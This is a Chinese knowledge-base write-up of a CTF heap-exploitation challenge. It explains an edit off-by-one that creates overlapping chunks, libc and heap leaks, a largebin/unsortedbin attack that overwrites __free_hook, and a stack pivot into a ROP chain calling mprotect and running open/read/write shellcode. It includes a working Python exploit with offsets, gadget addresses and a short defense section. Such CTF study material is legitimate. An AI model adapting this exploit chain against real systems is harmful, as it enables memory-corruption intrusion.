---
id: ctf-pwn-heap-offbyone-largebin-unsortedbin-freehook-stackpivot-seccomp-shellcode
title: heap 题 edit off-by-one 改 size 造重叠 → largebin/unsortedbin attack 在 __free_hook 前分配 chunk 写 mov rsp,[rdi+0xa0] 栈迁移 → ROP mprotect + shellcode（seccomp 仅 open/read/write）
type: scenario
domain: ctf
path: ctf/pwn
technique: heap-offbyone-largebin-unsortedbin-freehook-pivot-orw-shellcode
tags:
- ctf
- pwn
- heap
- off-by-one
- largebin-attack
- unsortedbin-attack
- free-hook
- stack-pivot
- seccomp
- shellcode
- orw
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1321
  verified_at: '2026-12-16T13:37:25+08:00'
  notes: 已对照原文与 exp/截图核对：edit off-by-one 改 size、unsortedbin 泄漏 libc/heap、largebin+unsortedbin attack 写 __free_hook、0x47b75 栈迁移、mprotect+shellcode ORW 均与原文一致；修正两处表述；未复测。
url: /docs/ctf/pwn/ctf-pwn-heap-offbyone-largebin-unsortedbin-freehook-stackpivot-seccomp-shellcode/
draft: false
kb_aliases:
- babyheap 题解
- largebin + unsortedbin attack 打 __free_hook
- free_hook 写栈迁移 gadget
- seccomp orw 堆题 ROP+shellcode
---

## 一句话结论

一道 seccomp 只允许 open/read/write 的堆题：菜单 add/edit/show/free 的 **edit 存在 off-by-one**（写 content 多写 1 字节可改相邻 chunk 的 size）。用改大的 size 制造重叠 → free 后从 unsorted bin 泄漏 libc/heap → 第二次用同样手法对 large bin 做 **largebin attack + unsortedbin attack**，让 malloc 在 `__free_hook-0x20` 返回 chunk，把 `__free_hook` 写成栈迁移 gadget（`mov rsp, qword ptr [rdi+0xa0]; …`，libc+0x47b75），free 时 rsp 切到堆上的 ROP 链：`pop rdi; ret` → `pop rdx; pop rsi; ret` → `mprotect(heap, 0x2000, 7)` → 跳到堆上 shellcode 执行 `open("./flag")+read+write` 读出 flag。

## 原理

- **漏洞**：`edit(idx, content)` 向 chunk 写内容时没有按实际分配的长度截断，多写 1 字节（“edit 的时候 off by one”）。这 1 字节落在下一 chunk 的 size 字段最低字节，可把 size 改大（如 exp 中改 0x31→0x80+0x40、0x50→0x90+0x50 等），使两次分配区间重叠。
- **seccomp**：`seccomp-tools dump babyheap` 显示只 kill `socket / execve / fork / prctl / vfork / ptrace / kill / clone`，其余（open/read/write 等）ALLOW → 不能直接 getshell，需要 ROP mprotect + shellcode 做 ORW。
- **leak**：重叠 chunk free 后进 unsorted bin，`show` 读出 main_arena 指针 → `libcbase = leak - 3951480`；再利用同手法 free 小 chunk 读出 heap 指针（`heapbase = leak - 528 - 0x300 - 0x20`）。
- **free_hook 分配**：对 0x420 大小的一组 chunk 施同一 off-by-one 改 size，`free(4); free(8); add(0x440); free(4)` 后，把 large bin 的 `bk_nextsize`/`fd` 等指到 `__free_hook-0x20` 附近（`edit(7, p64(0)+p64(libc.sym['__free_hook']-0x20))` 等两次编辑），随后 `add(0x48)` 让 malloc 返回 `__free_hook-0x20` 的 chunk，从而能覆写 `__free_hook`。
- **栈迁移 + ROP**：把 `__free_hook` 写成 `libcbase+0x47b75`（`mov rsp, qword ptr [rdi+0xa0]; ...`）；在 idx10 的 0x100 chunk 里布置 `{0xa0: p64(heapbase+0x10+3104), 0xa8: p64(libc.address+0x209B5)}`，让 rdi 指向包含新栈顶指针的伪造结构。`free(10)` 触发 `__free_hook(ptr)`，rsp 被切到堆上 idx11（0x400 chunk）里预先写好的 ROP：
  - `pop rdi; ret`（libc+0x21102）→ `heapbase`
  - `pop rdx; pop rsi; ret`（libc+0x1150c9）→ `7`, `0x2000`, `mprotect`
  - 跳到 `heapbase+0x48+3104` 处的 shellcode：`xor rsi,rsi; mov rax,SYS_open; call here; .string "./flag"; here: pop rdi; syscall;` 读入并 `write(1, buf, 0x100)`，最后 exit。
- **与同型题的关系**：作者注“类似 heap_master 一题，但这里并不改 dl_open_hook，而是改_free_hook”。

## 触发条件

- 具备 add/edit/show/free 的堆菜单题，edit 可越界 1 字节写下一 chunk 的 size（或等价 off-by-one）。
- 有 unsorted/large bin 可泄漏 libc/heap 地址；保护能支持上述利用（exp 针对 glibc 2.x 64 位，libc 符号由本地 ELF 提供）。
- 题目 seccomp 禁用 execve 等，仅允许 open/read/write → 需要 mprotect+shellcode 或 ROP ORW。

## 利用步骤

1. 准备 chunk 布局：`add(0x78)/add(0x38)/add(0x420)/add(0x30)/add(0x60)/add(0x20)/add(0x88)/add(0x48)/add(0x420)/add(0x20)/add(0x100)/add(0x400)`（后两个分别放伪造结构和 ROP+shellcode）。
2. 第一次 off-by-one：`free(0); edit(2, 0x3f0*'a'+p64(0x100)+p64(0x31)); edit(1, 'a'*0x30+p64(0x80+0x40)); free(2); add(0x78); show(1)` → 读 libc 指针得 libcbase。
3. 再 `add(0x30); free(4); free(2); show(1)` 读 heap 指针得 heapbase；`add(0x50)` 进入 large 处理。
4. 第二次 off-by-one + largebin/unsortedbin attack：对第二组 `free(6); edit(8, 0x3f0*'a'+p64(0x100)+p64(0x31)); edit(7, 'a'*0x40+p64(0x90+0x50)); free(8); add(0x430); add(0x88); add(0x440); free(4); free(8); add(0x440); free(4); edit(7,p64(0)+p64(libc.sym['__free_hook']-0x20)); edit(1,p64(0)+p64(libc.sym['__free_hook']-0x20+8)+p64(0)+p64(libc.sym['__free_hook']-0x20-0x18-5)); add(0x48)` → 在 `__free_hook-0x20` 分配出可写 chunk。
5. `edit(4, 'a'*16+p64(libc.address+0x47b75))` 把 `__free_hook` 写为栈迁移 gadget。
6. 写好 idx11 的 ROP 链（mprotect + shellcode），`edit(10, flat({0xa0:p64(heapbase+0x10+3104), 0xa8:p64(libc.address+0x209B5)}))`，`free(10)` 触发 → ORW 读 flag。

## PoC

```python
# 关键片段（pwn exp 精简）
add(0x78); add(0x38); add(0x420); add(0x30); add(0x60); add(0x20)
add(0x88); add(0x48); add(0x420); add(0x20); add(0x100); add(0x400)
free(0)
edit(2, 0x3f0*'a' + p64(0x100) + p64(0x31))      # off-by-one 伪造 chunk 头
edit(1, 'a'*0x30 + p64(0x80+0x40))                # 改 size 造重叠
free(2); add(0x78); show(1)
libc.address = u64(rl()[1:-1].ljust(8,'\x00')) - 3951480
add(0x30); free(4); free(2); show(1)
heapbase = u64(rl()[1:-1].ljust(8,'\x00')) - 528 - 0x300 - 0x20
add(0x50)
free(6); edit(8, 0x3f0*'a'+p64(0x100)+p64(0x31)); edit(7, 'a'*0x40+p64(0x90+0x50)); free(8)
add(0x430); add(0x88); add(0x440)
free(4); free(8); add(0x440); free(4)
edit(7, p64(0)+p64(libc.sym['__free_hook']-0x20))
edit(1, p64(0)+p64(libc.sym['__free_hook']-0x20+8)+p64(0)+p64(libc.sym['__free_hook']-0x20-0x18-5))
add(0x48)                                          # 分配在 __free_hook-0x20
edit(4, 'a'*16 + p64(libc.address+0x47b75))        # free_hook = mov rsp,[rdi+0xa0]; ...
rop  = p64(libc.address+0x21102) + p64(heapbase)                      # pop rdi; ret
rop += p64(libc.address+0x1150c9) + p64(7) + p64(0x2000) + p64(libc.sym['mprotect'])  # pop rdx; pop rsi; ret
rop += p64(heapbase+0x48+3104) + shellcode_orw     # open("./flag")/read/write
edit(11, rop)
edit(10, flat({0xa0: p64(heapbase+0x10+3104), 0xa8: p64(libc.address+0x209B5)}))
free(10)                                            # 触发 pivot → ROP → shellcode
```

说明：按原文 exp 整理（远程地址、管道代码已去）；原文完整 exp 在真实远端跑通，本会话未复测。

## 变体与关联

- 关联：[[ctf-pwn-vm-heap-uaf-largebin-environ-stack-rop]]（largebin 打 environ 栈 ROP）、[[ctf-pwn-http-api-delete-size-uaf-freehook-setcontext-orw]]（free_hook + setcontext ORW）、[[binary-pwn-sandbox-escape-short-shellcode-mprotect-reread-rsp-shift]]（短 shellcode mprotect）、[[binary-pwn-stack-srop-mprotect-openat-shellcode-seccomp]]（seccomp 下 mprotect+shellcode）。
- 变体：同法可打 `__free_hook` 以外的 `__malloc_hook`/`_IO_list_all`；seccomp 允许 setcontext 时可用 `free_hook → setcontext+53` 做 SROP 而不必 mprotect。

## 检测与防御

- 出题/防护：对 edit 按 chunk 实际大小截断输入（`read` 长度 = size），或加 canary/改校验；启用 seccomp 时把 mprotect 也禁掉并开启全 RELRO。
- 分析：ET_REL/RELRO 检查 + 关注 edit 长度判断；glibc 新版本 largebin attack 已被修补（2.30+ 校验 bk_nextsize），老版本才可用。
